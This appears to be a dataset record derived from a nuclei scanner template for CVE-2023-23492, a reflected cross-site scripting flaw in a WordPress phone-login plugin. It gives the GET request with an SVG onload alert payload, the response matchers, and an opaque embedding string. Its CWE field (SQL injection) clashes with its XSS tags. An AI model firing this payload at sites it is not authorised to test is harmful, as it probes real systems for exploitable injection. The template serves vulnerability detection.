# Slot: cf5645f28dc2dada
## Domain
security/nuclei/high

## Invariant
Login with Phone Number - Cross-Site Scripting

## Context
tags: cve2023, cve, login-with-phonenumber, wordpress, wp, wp-plugin, xss, tenable, idehweb, vuln
cwe: CWE-89
provenance: nuclei-templates/http/cves/2023/CVE-2023-23492.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-admin/admin-ajax.php?action=lwp_forgot_password&ID=<svg%20onload=alert(document.domain)>']

## Gate
- word part=body values=['<svg onload=alert(document.domain)>', 'message":"Update password'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
7ufs6vr9AwXvBwgMCQgH8/YA+f8JBwTn5P74//HeBv4L9hQG8wIBFQgG/v305AoLBPEa/wAfCAMpAvcACf7GNAMJ9/j5D+v4ABoRGO7uBff2BAz1FAILFQj87+0WBu3oGwDkf/UL/vcN9NnnBPYHARPnBAH0+SUGAOoO/QEZCg0AEQYB/BAJ+QcLDOr+6/vs9xjiEArrCivu+PYVHgkLAw31/igGy/4E9OX4/vz6+vj7EQEI5wjyDf4G9AEeE/354gEGE/z5Dt8uBPYI9xH8+hH9/gIp+O4G4RUYBeAH9YboDwDj6Ajt8wcaG/7aAgYa3gQAAPX7/RUBJgEC9gwGEdgp9PMQB/voFALq/vfw+Qr/EBMBExYB9Pbf9QT18/IF+QjwLwoGJgIQBAH69fEECvgY+foNDhMRCvPp79oR8J0F/SP0+gHt6fUKBw8IBg8K8vsUA/EvEQP/DBQdDvLhLwUM8AP2A+7bBvUAAvQCAgsLB//8BAEZD+HyBvr8DBLq

## Metadata
- source: marked
- severity: high
